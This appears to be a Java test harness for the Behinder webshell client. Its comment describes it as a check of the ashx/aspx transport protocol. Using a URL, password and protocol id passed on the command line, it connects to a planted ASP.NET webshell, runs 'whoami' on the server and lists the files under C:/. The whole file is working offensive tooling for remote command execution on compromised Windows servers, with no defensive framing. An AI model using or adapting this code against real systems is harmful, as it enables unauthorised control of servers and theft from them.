import net.rebeyond.behinder.core.ShellService;
import org.json.JSONObject;

/** ashx/aspx 原生协议验证：type=aspx + transProtocolId=43 (c6e_ashx) */
public class WireAshx2 {
    public static void main(String[] a) throws Exception {
        JSONObject sh = new JSONObject();
        sh.put("url", a[0]);
        sh.put("type", "aspx");
        sh.put("password", a[1]);
        sh.put("transProtocolId", Integer.parseInt(a[2]));
        sh.put("id", 0);
        sh.put("headers", "");
        ShellService svc = new ShellService(sh);
        try {
            System.out.println("[1] doConnect = " + svc.doConnect());
        } catch (Throwable t) {
            System.out.println("[1] doConnect ERR: " + t.getClass().getSimpleName() + " " + t.getMessage());
        }
        try {
            JSONObject r = svc.runCmd("whoami", "C:/");
            System.out.println("[2] runCmd whoami: status=" + r.optString("status") + " msg=[" + r.optString("msg").trim().replace("\r","") + "]");
        } catch (Throwable t) {
            System.out.println("[2] runCmd ERR: " + t.getClass().getSimpleName() + " " + t.getMessage());
        }
        try {
            JSONObject r = svc.listFiles("C:/");
            System.out.println("[3] listFiles bytes=" + r.toString().length());
        } catch (Throwable t) {
            System.out.println("[3] listFiles ERR: " + t.getClass().getSimpleName() + " " + t.getMessage());
        }
    }
}
